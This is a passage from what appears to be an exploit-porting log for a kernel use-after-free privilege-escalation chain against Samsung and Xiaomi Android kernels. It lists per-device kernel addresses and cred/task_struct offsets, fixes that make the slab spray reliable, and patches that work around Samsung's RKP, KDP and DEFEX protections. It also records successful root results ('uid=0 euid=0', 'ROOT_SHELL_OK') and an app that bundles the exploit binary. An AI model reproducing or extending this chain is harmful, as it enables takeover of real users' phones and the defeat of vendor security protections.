  `.BTF` `8596ca24a2316e4d52a30f206bba1adf733d3e61ecca5c760222e284caef1a2b`.
  `vmlinux-to-elf` reconstructs the kallsyms ELF at base
  `0xffffffc008000000` with **126 451 symbols** (note: the 5.15 base here is
  `0xffffffc008…`, not the 6.6 `0xffffffc080…`).
- **F3** `timer_site = 0xffffffc008206cb4`: `do_timer_create` loads
  `posix_timers_cache` (`0xffffffc00acde768`) into `x0` at
  `0xffffffc008206cac` and calls `kmem_cache_alloc` at
  `0xffffffc008206cb0`; dataflow-checked with `sitecheck.py`.
  `copy_process_low21 = 0xc9f74`: `dup_task_struct`'s
  `bl kmem_cache_alloc(task_struct_cachep)` is at `0xffffffc0080c9f70` and
  returns to `0xffffffc0080c9f74` (5.15 has no `kmem_cache_alloc_node` here).
- **F4** BTF: `struct cred` is `0xb0` with a 4-byte `usage` at `0x0`, `uid
  0x4`, `euid 0x14`, `cap_inheritable 0x28`, `security 0x78`, `user 0x80`,
  `user_ns 0x88`, `ucounts 0x90`, `group 0x98`; `cred_init` rounds `cred_jar` to
  `0xc0`. `task_struct` is `0x1200` with `cred` at `+0x798` (`real_cred
  +0x790`); `k_itimer` is `0x108` with the `cpu_timer` node at `+0x78`.
  `arch_task_struct_size` is absent, so `task_alloc_bytes = 0x1200`.
- **F5** `selinux_state 0xffffffc00ad8e600`,
  `panic_on_warn 0xffffffc00aa8add0`, `root_user 0xffffffc00aab16d0`,
  `init_user_ns 0xffffffc00ac294c0`, `init_ucounts 0xffffffc00aab2ae8`,
  `init_groups 0xffffffc00aab2770`. DEFEX `creds_fast_hash` is its own symbol
  at `0xffffffc00ae0f770` (`creds_hash 0xffffffc00adcf770` + `0x40000`),
  which `get_task_creds` indexes directly for `pid <= 0x8000` (the same
  shape as the 6.6 S26 FE / S25 Edge builds). LSM order is
  `capability,safesetid,integrity,selinux`; only SELinux has a 32-byte
  `lbs_cred`, so `selinux_blob_off = 0x0`, `selinux_sid_kernel = 1`.
- **F6** `validate_conf.py`: 0 errors (call site and `copy_process` low21
  match the vmlinux, 6/6 symbols; worst object node `0x1f68` / cred end
  `0x2030` spills, retry path). `target` prints `target=lynx`,
  `pagesize=4096`, the full banner and `timer_site=0xffffffc008206cb4`,
  exit 0. A foreign banner was exercised in QEMU by rewriting the shim copy's
  six `abS911BXXUAGZIF` strings to `abS916BXXUAGZIF` (the S23+ suffix): the
  binary refuses with `conf release prefix mismatch: conf=…abS911BXXUAGZIF
  running=…abS916BXXUAGZIF`, exit 1, before any kernel access. All 29 bundled
  confs still validate with 0 errors.
- **F7–F10** pass in QEMU on the first attempt
  (`timerroot-port/work/qemu/logs/mass.json` at the time of the port; the
  current file of that name holds a later kunzite run, so cite the s23
  transcript — `logs/samsung-s23-*` — or re-run it), against the factory
  kernel booted through the QEMU-only vendor-hook shim below.
  Slabinfo reports `posix_timers_cache` object `264` (`0x108`), 31 objects at
  `pagesperslab 2` (order 1), `task_struct` `4608` (`0x1200`) and `cred_jar`
  `192` (`0xc0`); `target` prints the banner, `pagesize=4096` and the profile
  `timer_site`; `ids` `page_alloc=263 page_free=261 pairs=1029`; `probe`
  `recs=4096 kept=4096`; `leak` 512/512 votes.
- **F11 blocked: no `CONFIG_POSIX_CPU_TIMERS_TASK_WORK`.** This is a 5.15
  arm64 kernel, which does not select `HAVE_POSIX_CPU_TIMERS_TASK_WORK`, so
  the timer-free (`posix_cpu_timers_exit`) path is never armed the way the
  exploit needs. The old `resuid=0/0/0` line came from a pre-uid-2000,
  root-harness run. A 2026-11-28 re-run reproduces the batch signature
  verbatim (`pcp reclaim go`, `free_seen=1 burst hit=1`, `reaping`,
  `write mode=zero`, then `[!] plant N left child uid=2000` ×6).
  Unsupported by configuration; do not retry. F12/F13 stay pending on a
  device.
- **QEMU note** the factory `Image` does **not** boot under
  `qemu-system-aarch64` unmodified (same class of failure as a15xzh and
  s25edge): RKP calls into the Knox secure monitor (`smc #0` in the `uh_call`
  trampoline) and the hypervisor-backed page-table/RO-cred/DEFEX paths have no
  hypervisor to talk to. Verification used a **throwaway patched copy**
  (`/tmp/opencode/s23/Image.qemu`, built by `mkshim.py`; both are kept under
  `work/s23/qemu-shim/` in the port tree so the run can be reproduced). The
  factory artifacts in `work/s23/` stay unmodified and **no constant was
  derived from the shim**. Six patches, all static VA → file offset = VA −
  `0xffffffc008000000`:

  | VA | original | shim | why |
  |---|---|---|---|
  | `0xffffffc0080152f8` | `smc #0` (`d4000003`) | `mov x0,xzr` (`aa1f03e0`) | `uh_call` returns 0 (success) instead of trapping |
  | `0xffffffc0080563bc` | `blr x8` (`d63f0100`) | `bl early_pgtable_alloc` (`949e2c2e`) | PGD-level allocator fallback; RKP hands out hypervisor page tables |
  | `0xffffffc0080567d0` | `blr x8` (`d63f0100`) | `bl early_pgtable_alloc` (`949e2b29`) | lower-level allocator call site (same reason) |
  | `0xffffffc00a7d8c0c` | `mov w8,#1` (`52800028`) | `mov w8,#0` (`52800008`) | leaves `kdp_enable = 0`; the stock `get_cred()`/`copy_creds()` path runs instead of `prepare_ro_creds()` |
  | `0xffffffc00a803968` | `tbz w8,#0,…` (`36000088`) | `b` to the existing unlocked-boot return (`14000001`) | `defex_load_rules` skips the hypervisor-signed rules file |
  | `0xffffffc008506504` | `mov w0,#0xc002` … `bl uh_call` (8 words) | fill `V`: `V[0]=fc->root`, `V[8]=root->d_sb`, `V[0x10]=0`, `V[0x40]=mnt` | KDP's separate `vfsmnt_cache` object (`mount+0x160`) is normally filled by the hypervisor |

  The failure ladder: unmodified → RKP traps in `rkp_robuffer_init` on the
  secure-monitor call; with only the `uh_call` patch → `BUG` in
  `__create_pgd_mapping+0x798`; one allocator site → prefetch abort on the
  EL1h vector; both → `prepare_ro_creds` panics with `KDP Call failed`; with
  `kdp_enable = 0` → `defex_load_rules` panics with
  `[DEFEX] Signature mismatch`; skipping the rules load → userspace. Two
  further faults are specific to this 5.15 build: `vfs_create_mount+0x180`
  (`ldr [x9,#0x4e0]` off the unfilled `vfsmnt_cache`) and `shmem_init+0x8c`
  (`str` through the `V+0x40` `real_mount` back-pointer). Filling the object in
  the second (now no-op) `uh_call` block fixes both; the unchanged `0x6524`
  setup code then runs against a valid mount.
- **QEMU harness** (harness-only, outside this repo — `work/qemu/` in the port
  tree): the same `mass.py --only samsung-s23 --image
  /tmp/opencode/s23/Image.qemu` path as s25edge, so the factory `Image` under
  `xi/s23-boot/` stays untouched. The conf constants are the factory ones; the
  boot banner is read from the image actually booted.

### samsung s23fe — `5.10.240-android12-9-33420454-abS711BXXSJGZI6` (Samsung mode)

`conf/cve-2026-98260/unsupported/samsung-s23fe-5.10.240.conf`, for the Samsung Galaxy S23 FE
(SM-S711B, Exynos 2200, EUX firmware `S711BXXSJGZI6`, Android 16, patch
2026-10, 4K pages). This is the **first 5.10 profile** in the tree: every
other profile is 5.15/6.x, and 5.10 has no `struct cred::ucounts`, so the
cred chain needed a different shape (see F4/F6 below). It is also the first
Exynos profile. The sibling `s23fe_sm-s711u1_snapdragon` image in the port
workspace is a different build (different `Image` hash and text layout) and
is not usable for this profile.

- **F1** banner `Linux version 5.10.240-android12-9-33420454-abS711BXXSJGZI6`
  (`dpi@SWDK3801`, clang 12.0.4, `#1 SMP PREEMPT Fri Sep 18 13:53:09 KST
  2026`), 4K pages, VA39. The embedded IKCONFIG confirms
  `ARM64_4K_PAGES=y`, `ARM64_VA_BITS=39`, `SECURITY_DEFEX=y`, `KDP=y`,
  `KDP_CRED=y`, `SLUB=y`, `SLUB_DEBUG=y`, `CFI_CLANG=y`,
  `SHADOW_CALL_STACK=y`, `MEMCG_KMEM=y`. There is **no BTF**. The vulnerable
  `begin_new_exec` order is intact: `bl exec_mmap` at
  `0xffffffc008387c78`, then `bl posix_cpu_timers_exit` at
  `0xffffffc0081a3db0`, then `bl exit_itimers` at `0xffffffc0081a1f14`
  (`begin_new_exec` itself is at `0xffffffc0083872f4`). `_uh_call` is
  `hvc #2` on this build (not `smc`), unlike the 5.15/6.6 Samsung images.
- **F2** factory `boot.img`
  `sha256 9fe5dd7050673563812f54aa030d4ace8e49fae102d6c90bfbd52d1eb58aca42`
  (64 MiB, `boot.img.lz4` inside the AP tar); extracted `Image`
  `dd9838fae388faccdaeb3048f4d4486b0949bd91548b9a4c186493b07bd7cbc0`
  (33 412 928 bytes), `kernel_format raw-arm64`, `os_version_hdr 12.0.0`,
  `os_patch_level 2026-10`. `vmlinux-to-elf` reconstructs the kallsyms ELF
  at base `0xffffffc008000000` with **117 263 symbols**; the KMI is
  `android12-5.10`.
- **F3** `timer_site = 0xffffffc0081a2db0`: `do_timer_create` loads
  `posix_timers_cache` (`0xffffffc00a1b6a50`) into `x0` at
  `0xffffffc0081a2dac` and calls `kmem_cache_alloc` there; `sitecheck.py`
  confirms this is the only `posix_timers_cache` allocation site.
  `copy_process_low21 = 0xd2c4c`: `dup_task_struct`'s
  `bl kmem_cache_alloc(task_struct_cachep 0xffffffc00a16e188)` is at
  `0xffffffc0080d2c48` and returns to `0xffffffc0080d2c4c` (5.10 has no
  `kmem_cache_alloc_node` in this path). The validator initially reported
  `0xd0a6c`; disassembly showed that is `copy_signal`'s `sig_cachep`
  allocation, i.e. a false match — the `dup_task_struct` site wins.
- **F4** no BTF, so the layout comes from `fork_init`/`cred_init` literals,
  `init_cred` static data and `prepare_creds`/`commit_creds`:
  `k_itimer` is `0x108` with the `cpu_timer` node at `+0x78`. `struct cred`
  is `0xa8` (`cred_jar` object `0xc0`) with a 4-byte `usage` at `0x0`,
  `uid 0x4`, `euid 0x14`, caps `0x28..0x48` (5 words), `security 0x78`,
  `user 0x80`, `user_ns 0x88`, `group 0x90`, non_rcu/rcu union `0x98`.
  **5.10 has no `cred->ucounts`** (and no `init_ucounts` symbol): the profile
  pins `cred_ucounts_off = cred_group_off = 0x90`, so the later groups write
  overwrites the ucounts write, and `init_ucounts` points at
  `ucounts_hashtable 0xffffffc00a16efc8`, which is only ever written and
  never dereferenced. `task_struct` is `0x1280` (`fork_init` literal, no
  vendor extension) with `cred` at `+0x780`; the trace `alloc_req_off` is
  `0x10`.
- **F5** `selinux_state 0xffffffc00a2c4e50`,
  `panic_on_warn 0xffffffc009ed9dc0`, `root_user 0xffffffc009f03960`,
  `init_user_ns 0xffffffc009f03710`, `init_groups 0xffffffc009f04b90`.
  DEFEX `creds_fast_hash` is its own symbol at `0xffffffc00a3493b0`
  (`creds_hash 0xffffffc00a3093b0` + `0x40000`); `get_task_creds` indexes it
  directly as an 8-byte pointer array for `pid <= 0x8000`
  (`cmp w25, #0x8, lsl #12`). The LSM list is
  `capability,safesetid,integrity,selinux`: only SELinux has a 32-byte cred
  blob, so `selinux_blob_off = 0x0`, `selinux_sid_kernel = 1` (the same
  shape as the 6.6 S26 FE / S25 Edge builds). `fullcap = 0x1ffffffffff`.
- **F6** `validate_conf.py`: 0 errors across all 30 confs (call site and
  `copy_process` low21 match, 6/6 symbols; the validator needed a fallback
  that accepts the `dup_task_struct` site when `copy_process` itself no
  longer contains the allocation). Host build `--selfcheck`: 0 failures
  (`libc` shim + `FAKE_REL`); `target` prints the full banner,
  `pagesize=4096`, `timer_site=0xffffffc0081a2db0` and `samsung=1`. A
  foreign 5.15 Samsung banner is refused with
  `conf release prefix mismatch` before any kernel access, and the 16K
  profile still refuses a 4K host page size.
- **F7–F10** pass in QEMU on the first shim boot (`logs/mass-s23fe.json`),
  against the factory kernel booted through the QEMU-only vendor-hook shim
  below. Slabinfo reports `posix_timers_cache` object `264` (`0x108`), 31
  objects at `pagesperslab 2` (order 1), `task_struct` `4736` (`0x1280`) and
  `cred_jar` `192` (`0xc0`); `target` prints the banner, `pagesize=4096` and
  `timer_site=0xffffffc0081a2db0`; `ids` `page_alloc=260 page_free=258
  pairs=1029`; `probe` `recs=4096 kept=4096` with a `pair … agree=1`; `leak`
  512/512 votes.
- **F11 blocked: no `CONFIG_POSIX_CPU_TIMERS_TASK_WORK`.** A 5.10 arm64
  kernel does not select `HAVE_POSIX_CPU_TIMERS_TASK_WORK`, so the exploit's
  timer-free path is not armed. The old `resuid=0/0/0` + `ROOT_SHELL_OK`
  lines in `logs/samsung-s23fe-f11.log` come from the pre-uid-2000
  root harness and are not evidence. A 2026-11-28 re-run reproduces the batch
  signature (`pcp reclaim go`, `free_seen=1 burst hit=1`, `reaping`,
  `write mode=zero`, then `[!] plant N left child uid=2000` ×6).
  Unsupported by configuration; do not retry. F12/F13 stay pending on a
  device.
- **Samsung endgame** under `--samsung fake` (same shim; harness log
  `logs/samsung-s23fe-fake.log`): `defex_hash` clears
  `creds_fast_hash[197]`, then the `fake_cred`, `selinux_state`, `fake_uid`
  and `fake_euid` plants each land on the first attempt (`free_seen=1` /
  `burst hit=1`, `[ksu] panic_on_warn=0`), and the worker reports
  `uid=0 euid=0` with `setuid(0)=0 errno=0`. **This log is pre-rule**: it has
  no `runhigh: uid=2000` line, so the `resuid=0/0/0` it records comes from
  the root harness and does not prove the write landed from an unprivileged
  caller. It is recorded here only as the stage-ladder evidence it is. The
  KDP-safe setup then
  `unshare(CLONE_NEWNS)`es, remounts `/` private and fails the ksud bind
  mount with `errno=2` (the QEMU initramfs has no ksud source), runs the
  stage script and stops at `[ksu] ksud missing` / `KSU_MISSING`, worker
  `exit=0x100`, child `exit status=0`, then parks with the fake-cred page
  held exactly as designed. F12/F13 stay pending on a device.
- **QEMU note** the factory `Image` does **not** boot under
  `qemu-system-aarch64` unmodified (same class of failure as a15xzh, s23
  and s25edge): RKP/KDP call the Exynos secure monitor over `hvc` and the
  hypervisor-backed page-table/RO-cred/DEFEX paths have no EL2 behind them.
  Verification used a **throwaway patched copy**
  (`work/xi/s23fe-boot/qemu-shim/Image.qemu`, built by the `mkshim.py` next
  to it so the run can be reproduced); the factory artifacts in
  `work/xi/s23fe-boot/` stay unmodified and **no constant was derived from
  the shim**. Nine logical changes, all static VA → file offset =
  VA − `0xffffffc008000000`:

  | VA | original | shim | why |
  |---|---|---|---|
  | `0xffffffc008016128` | `hvc #2` (`d4000002`) | `mov x0,xzr` (`aa1f03e0`) | `_uh_call` returns 0 (success) instead of trapping; covers all 66 call sites |
  | `0xffffffc00807b718` | `blr x8` (`d63f0100`) | `bl early_pgtable_alloc` (`947398c9`) | PGD-level allocator fallback; RKP hands out hypervisor page tables |
  | `0xffffffc00807bae0` | `blr x8` (`d63f0100`) | `bl early_pgtable_alloc` (`947397d7`) | lower-level allocator call site (same reason) |
  | `0xffffffc009d58930` | `mov w8,#1` (`52800028`) | `mov w8,#0` (`52800008`) | leaves `kdp_enable = 0`; the stock `get_cred()`/`copy_creds()` path runs instead of `prepare_ro_creds()` |
  | `0xffffffc009d819f4` | `bl do_load_rules` (`97ffff97`) | `mov w0,wzr` (`2a1f03e0`) | `defex_load_rules` skips the hypervisor-signed rules file |
  | `0xffffffc0083ac2f0` | `_uh_call(0x83000213)` block (7 words) | fill `V`: `V[0]=fc->root`, `V[8]=root->d_sb`, `V[0x38]=mount` | `vfs_create_mount` normally lets the hyp fill the 0x40-byte `vfsmnt_cache` object; `kern_mount` consumes `V[0x38]` |
  | `0xffffffc008d1b548` | `bl _uh_call` (0x83000211) | `str x19,[x20,#0x38]` (`f9001e93`) | `kdp_mnt_alloc_vfsmount`: owner back-pointer for **every** `alloc_vfsmnt` (cloned mounts in `clone_mnt`) |
  | `0xffffffc008d1b40c` / `0xffffffc0083ace8c` | `mov x4,xzr; mov x5,xzr; bl _uh_call` (0x83000213) | `str x2,[x1]; str x3,[x1,#8]; nop` | `kdp_set_mnt_root_sb` helper and `clone_mnt`'s inlined copy: fill `mnt_root`/`mnt_sb` |
  | `0xffffffc008d1b450` / `0xffffffc008d1b494` / `0xffffffc008d1b4d8`, `0xffffffc0083ace54` / `0xffffffc0083ad018` | `bl _uh_call` (0x83000215) | `str w2,[x1,#0x10]` (`b9001022`) | the three `mnt_flags` helpers and `clone_mnt`'s two inlined copies: flags at `V+0x10` |

  The failure ladder, for anyone re-deriving the shim: unmodified →
  `hvc #2` undefined instruction in `_uh_call` (first caller
  `rkp_robuffer_init`); with only the `_uh_call` patch → `BUG` in
  `__create_pgd_mapping+0x798` (`rkp_ro_alloc_phys` returns 0, so the
  installed table descriptor has no valid address); patching one allocator
  site → prefetch abort on the EL1h vector; patching both →
  `prepare_ro_creds` panics with `KDP Call failed`; with `kdp_enable = 0` →
  `defex_load_rules` panics with `[DEFEX] Signature mismatch`; with the
  rules load skipped → userspace, but the first mount faults at
  `vfs_create_mount+0x100` (`ldr [x8,#0x8]`, `mnt_sb`) until that call's
  vfsmount object is filled (the hyp normally fills it; the object is 0x40
  bytes, and `kern_mount` consumes the owner at `+0x38`, not `+0x40`).
  With that fill F7–F11 pass, but the Samsung `unshare(CLONE_NEWNS)` path
  then dies in `copy_mnt_ns+0x280` (`ldr x10,[x10,#0x68]`, `x10 = 0`):
  `clone_mnt` allocates fresh vfsmounts through the three `_uh_call`
  mount ops (`0x83000211` owner, `0x83000213` root/sb, `0x83000215` flags)
  and their inlined copies, so the cloned mount has no owner/root/sb.
  Emulating those five call sites fixes `unshare` and the chain runs to
  `ksud missing`. `rkp_init` still runs and `[DEFEX] Normal mode` still
  logs.
- **QEMU harness** (harness-only, outside this repo — `work/qemu/` in the
  port tree): `mass.py --only samsung-s23fe --image
  work/xi/s23fe-boot/qemu-shim/Image.qemu`, the same path as s23/s25edge,
  so the factory `Image` stays untouched. The conf constants are the
  factory ones; the boot banner is read from the image actually booted.

### Samsung — spray-write fix (found while porting s26fe)

`--samsung fake` hung after `plant1 target=… zombie` on every attempt (3/3),
with no `free_seen`/`burst` line ever printed. Cause: `spray_thread()` wrote
its 8 KB payloads with a blocking `write()` to a socket whose peer is never
drained (that is what keeps the pages pinned). The Samsung chain plants
**twice** on the same pool — `defex_hash` (zero) then `fake_cred` (fake) — and
plant 1 leaves each queue ~full, so plant 2's first write parks inside
`write()`, `pthread_join()` never returns, and the chain stops right after the
zombie is observed. Single-plant paths (`verify`, plain `fake`, `permissive`)
never fill the pool that far, which is why this was never seen before.

Fix: the spray writes use `send(…, MSG_DONTWAIT)`. A write that would block
queues no new skbuff anyway — the peer never frees space — so every byte that
used to land still lands and the reclaim geometry is unchanged; the only
difference is that a full queue can no longer park a spray thread past a
`pthread_join()`.

Reproduced against the pre-fix binary on `s26fe` (3/3 hangs at the same point,
`logs/s26fe-samsungfake{,-2,-3}.log`); with the fix the chain no longer hangs,
but it exposed a second problem: the pool is shared across stages, and every
plant leaves ~768 MB of payloads queued forever, so each burst starts with
less free sndbuf than the one before it and late stages starve — a burst whose
victim page is never reclaimed by our spray (`burst hit=0`) kills the stage,
and a miss was treated as fatal. Best pre-recycle run reached the fourth stage
(`logs/s26fe-samsungfake-fixed5.log`, misses at plant 4); runs with larger
sysctls or more CPUs still lost at plant 2, so the residue is the binding
constraint, not capacity or CPU count.

Two further changes in `run_plant()`/`stage_write()` fix that:

- **Per-attempt pool recycle (`pool_reset`)**: at each `stage_write()` attempt
  the spray pool from the previous attempt is closed (both ends of every
  socketpair — closing purges the queued skbuffs and returns their pages
  immediately) and a fresh one is created, so every burst starts with full
  sndbuf. The fake cred makes one pool permanently special: from the moment
  `fake_cred` lands, the queued payloads *are* the page `task->cred` points
  into, so that pool (`pool_a`) is pinned for the life of the process and
  every later stage runs on a second pool (`pool_b`). A plain
  drain-after-each-zero-stage would have been wrong here — with the shared
  pool it would have freed the fake cred's page. Releasing a completed zero
  stage's pool is safe because its rb node was erased from its tree when the
  child was reaped and nothing else references payload content; a missed
  plant's pool is safe to release too because the zombie is held and never
  reaped, so its stale nodes are never dereferenced.
- **Burst miss is retryable** (`res->retry = 1` on `burst hit=0`): the
  single-stage paths already looped on `!ok`, but `stage_write()` treated a
  miss as stage-fatal. A miss writes nothing and pins nothing, so a fresh
  plant with a fresh pool is a clean retry.

Re-run on `s26fe` with both changes (`logs/s26fe-samsungfake-recycle.log`):
the chain completes all five writes — `defex_hash` hit on attempt 1, `fake_cred`
miss then hit on attempt 2, `selinux` attempt 1, `fake_uid` miss then attempt 2,
`fake_euid` miss then attempt 2 — and the worker reports `uid=0 euid=0
setuid(0)=0 resuid=0/0/0`; the run then stops at `ksud missing` by design.
F7–F11 were re-run after the fix and still pass, so the zero-write and
single-plant paths are unaffected.

### brussels — `6.12.69-android16-6-g586bfab1b9c5-abogki537510563-4k`

- **F1** `brussels` (Redmi Note 17 Pro Max 5G) `OS3.0.311.0.WDRMIXM`. 4K pages.
- **F2** kernel `sha256 604c9daab8b9f9889a23b31659f8f9f5e3488350218a3fa88c84e192f0460c3b`;
  133 582 symbols; BTF present.
- **F3** `init_posix_timers` → cache `size=0x100`; `alloc_posix_timer` →
  `bl kmem_cache_alloc_noprof` at `0xffffffc080579aa0`
  → **`timer_site = 0xffffffc080579aa4`**. The second site at `…9b1c` is the
  profiling path. `copy_process` → `bl kmem_cache_alloc_node_noprof` at
  `0xffffffc080194770` → **`copy_process_low21 = 0x194774`**.
- **F4** same 6.12 BTF layout as spinel: `cred` `0xb8`, `task_struct` `0x1440`
  (cred `0x900`), `k_itimer` `0x100` (`it` `0x78`).
  `task_alloc_bytes = 0x1640`.
- **F5** `selinux_state 0xffffffc08289abc8`, `panic_on_warn 0xffffffc0825eade0`,
  `root_user 0xffffffc0826121f0`, `init_user_ns 0xffffffc082611f78`,
  `init_ucounts 0xffffffc082613b88`, `init_groups 0xffffffc0826136b8`.
  `selinux_blob_off = 0x8` (landlock contributes 8 bytes first).
- **F6** 0 errors; `alloc_req_off = 0x10` matches BTF. `--selfcheck`:
  0 failures.

### Samsung — `g_slide` fix (found while porting a15xzh)

`--samsung fake` (and plain `fake`) parked on `no KASLR slide` before its
first write, so the endgame could never run. Cause: commit `227597d` moved an
`if (!g_slide) park_forever("no KASLR slide")` check to the top of the `fake`
branch, but `g_slide` was only ever assigned inside `run_plant()`, which runs
*after* that check. `calibrate_base()` had the slide in `site0` and threw it
away.

Fix: `calibrate_base()` now stores `g_slide = site0 - STATIC_TIMER_SITE` when
the vote succeeds. `run_plant()` still recomputes it from the site it captures,
so each write keeps its own authoritative slide.

Reproduced against HEAD (`git show HEAD:p7a/timer_p7a.c`, built with the same
NDK command) on both zephyr 5.15 and spinel 6.12:

| build | `timer fake` | `timer --samsung fake` |
|---|---|---|
| HEAD `timer_p7a.c` | `[!] no KASLR slide` → park | parked before `defex_hash` |
| fixed | writes `fake_cred` + `selinux_state`, child `resuid=0/0/0` | full chain, see the a15xzh section |

The zero-write `verify` path was unaffected either way (it never reads
`g_slide`) and was re-run after the fix on a15xzh and zephyr. Those runs are
**pre-rule**: they record `resuid=0/0/0` with no `runhigh: uid=2000` line, so
they show the path still works, not that the write lands from an unprivileged
caller. a15xzh is config-blocked anyway (see the config-gate section); zephyr
is 5.15 and blocked for the same reason. `app/src/main/assets/timer` was
rebuilt from the fixed source.

`validate_conf.py` needed two fixes for this port, both in the tool and not the
profiles: it resolved a profile to a vmlinux by the `release` field, which
Samsung profiles do not have (they set `release_prefix`), so the empty string
matched the first vmlinux alphabetically and reported 10 bogus symbol/BTF
mismatches; and its `copy_process_low21` cross-check only looked for
`kmem_cache_alloc_node`, which 5.15 does not emit here. With both corrected it
reports 0 errors for all 24 bundled profiles.

### samsung s24fe — `6.1.162-android14-11` (Samsung mode)

`conf/cve-2026-98260/samsung/samsung-s24fe-6.1.162.conf`, for the Samsung Galaxy S24 FE
(SM-S721B, Exynos 2400e, EUX firmware `S721BXXUFEZJ6`, Android 17, patch
2026-10, 4K pages). The factory artifacts are predownloaded in
`timerroot-port/samsung/s24fe_sm-s721b_exynos/` (`boot.img`, `boot.img.lz4`,
`Image`, `btf.bin`, `metadata.json`); the kallsyms ELF rebuilt from them lives
in `work/xi/s24fe-boot/`.

The Samsung release string on this Exynos family carries no model suffix, so
`uname -r` is exactly `6.1.162-android14-11` on the S24, S24+, S24 FE and the
reference S26 Ultra build. The profile therefore pins `device_model =
"SM-S721B"` and `android_release = "17"`, and `UserService` now prefers an
identity-pinned Samsung conf over a release-only one (see *Profile selection*
below).

- **F1** banner `Linux version 6.1.162-android14-11 (build-user@build-host)`
  (Android clang 17.0.2, `#1 SMP PREEMPT Mon Oct 19 11:41:26 UTC 2026`),
  4K pages. The vulnerable `begin_new_exec` order is intact: `bl
  posix_cpu_timers_exit` at `0xffffffc0083ae5a4`, then `bl exit_itimers` at
  `0xffffffc0083ae5b4` (`begin_new_exec` itself at
  `0xffffffc0083ae1bc`) — VULNERABLE.
- **F2** factory `boot.img`
  `sha256 f5f4109953959d8f09e3b3142d0ee1dfcce4cf069dae8b77cc2373146b6fe899`
  (64 MiB, Android boot header v4 with an **empty** `cmdline` field); the
  extracted `Image` is
  `2a9e9aa3be718dc51fd7e6c389d243c50a97ed9c13914fba2160304181850ebd`
  (38 832 640 bytes), `.BTF` is
  `d6991a6975155571d8ec653db9f00ec971af657fce0c5ac2b7453dbd7cb982e0`
  (5 997 046 bytes). `vmlinux-to-elf` rebuilds the kallsyms ELF at base
  `0xffffffc008000000` with **115 697 symbols**; KMI `android14-6.1`.
- **F3** `timer_site = 0xffffffc008194fe0`: `do_timer_create` loads
  `posix_timers_cache` (`0xffffffc00a53b3e0`, `adrp`/`ldr` off
  `0xffffffc00a53b000+0x3e0`) into `x0` at `0xffffffc008194fd8` and calls
  `kmem_cache_alloc` at `0xffffffc008194fdc`; `sitecheck.py` confirms this is
  the only `posix_timers_cache` allocation site. `copy_process_low21 =
  0xacb7c`: `dup_task_struct`'s `bl kmem_cache_alloc_node(task_struct_cachep)`
  at `0xffffffc0080acb78` returns to `0xffffffc0080acb7c` (6.1 does not
  inline `copy_process` into it, so the trace scan has a single candidate).
- **F4** BTF plus `init_posix_timers`/`cred_init`/`fork_init` literals:
  `k_itimer` is `0x108` with the `cpu_timer` node at `+0x78`; `struct cred`
  is `0xb0` (`cred_jar` object `0xc0`) with a 4-byte `atomic_t usage` at
  `0x0`, `uid 0x4`, `euid 0x14`, `cap_inheritable 0x28` (5 words),
  `security 0x78`, `user 0x80`, `user_ns 0x88`, `ucounts 0x90`,
  `group_info 0x98`; `task_struct` is `0x12c0` (BTF; there is no
  `arch_task_struct_size` bump on this build) with `cred` at `+0x838`; the
  trace `alloc_req_off` is `0x10`, matching the BTF
  `trace_event_raw_kmem_cache_alloc` shape.
- **F5** `selinux_state 0xffffffc00a5ea4a8`,
  `panic_on_warn 0xffffffc00a2eac00`, `root_user 0xffffffc00a310a00`,
  `init_user_ns 0xffffffc00a310770`, `init_ucounts 0xffffffc00a3121d8`,
  `init_groups 0xffffffc00a311d20`. DEFEX `creds_fast_hash` is its own
  kallsyms symbol at `0xffffffc00a66e9f8` (`creds_hash 0xffffffc00a62e9f8` +
  `0x40000`); `get_task_creds` indexes it directly as an 8-byte pointer array
  for `pid <= 0x8000`. `selinux_state - 8` is
  `avc_latest_notif_update.notif_lock` and BTF puts `enforcing` at bit 0, so
  the `-7` store lands on `enforcing`. `blobsim2.py` LSM order is
  `capability, safesetid, integrity, selinux`: only SELinux carries a 32-byte
  cred blob, so `selinux_blob_off = 0x0` and `selinux_sid_kernel = 1`.
  `fullcap = 0x1ffffffffff`.
- **F6** `validate_conf.py`: 0 errors over all 35 bundled confs; for this
  profile 6/6 symbols match the factory vmlinux, the `do_timer_create` call
  site and `copy_process_low21` match, and the worst case node `0x1f68` /
  cred end `0x2030` spills past the `0x2000` slab into the retry path
  (documented, designed). `--selfcheck` booted in QEMU: **0 failures** across
  the eleven invariants (`slab_size 0x2000`, `timer_site_low21 0x194fe0`,
  `copy_process_low21` in 21 bits, `cred_uid_off 0x4`, `fake_cred_off 0x18`,
  `cred_req 0xb0 < cred_alloc 0xc0`, `alloc_req_off 0x10`, linear window
  `0xffffff0000000000..0xffffffc000000000` below the image).
- **F7–F11** all pass in QEMU on the **first** shim boot
  (`work/qemu/logs/mass-s24fe.json`): slabinfo reports `posix_timers_cache`
  object `264` (`0x108`), 31 objects / 2 pages (order 1), `task_struct` `4800`
  (`0x12c0`, 6 objects / 8 pages, order 3) and `cred_jar` `192` (`0xc0`);
  `target` prints the banner, `pagesize=4096` and
  `timer_site=0xffffffc008194fe0`; `ids` `page_alloc=264 page_free=262
  pairs=1029`; `probe` `recs=4096 kept=4096`; `leak` 512/512 votes; verify
  reaches `child report uid=0 euid=2000 setuid(0)=0 errno=0 resuid=0/0/2000`
  plus `ROOT_SHELL_OK` (re-run 2026-11-28 under the uid-2000 rule, transcript
  `logs/samsung-s24fe-6.1.162.f11-pass.log`). F12/F13 stay pending on a
  device.
- **Profile selection** the four 6.1.162 Exynos models share one `uname -r`,
  so `confMatches()` alone cannot tell their profiles apart. `UserService`
  now keeps a `device_model`-pinned Samsung conf only when
  `ro.product.model` (and `ro.build.version.release`) match, and falls back
  to the unpinned conf otherwise — the old single-profile Samsung behaviour.
  The same rule already applied to `maybe-dirty` confs.
- **QEMU note** as with the other Exynos/Knox builds the factory `Image` does
  **not** boot under `qemu-system-aarch64` unmodified: `_uh_call` traps in the
  missing secure monitor and `defex_load_rules` panics with
  `[DEFEX] Signature mismatch`. Verification used a **throwaway patched
  copy** (`work/xi/s24fe-boot/qemu-shim/Image.qemu`, built by the `mkshim.py`
  next to it; `--no-pgd` stops the patch ladder at two words). The factory
  artifacts stay unmodified and **no constant was derived from the shim**:

  | VA | original | shim | why |
  |---|---|---|---|
  | `0xffffffc00803bbf0` | `hvc #0` (`d4000002`) | `mov x0,xzr` (`aa1f03e0`) | `_uh_call` returns 0 instead of trapping; covers every call site |
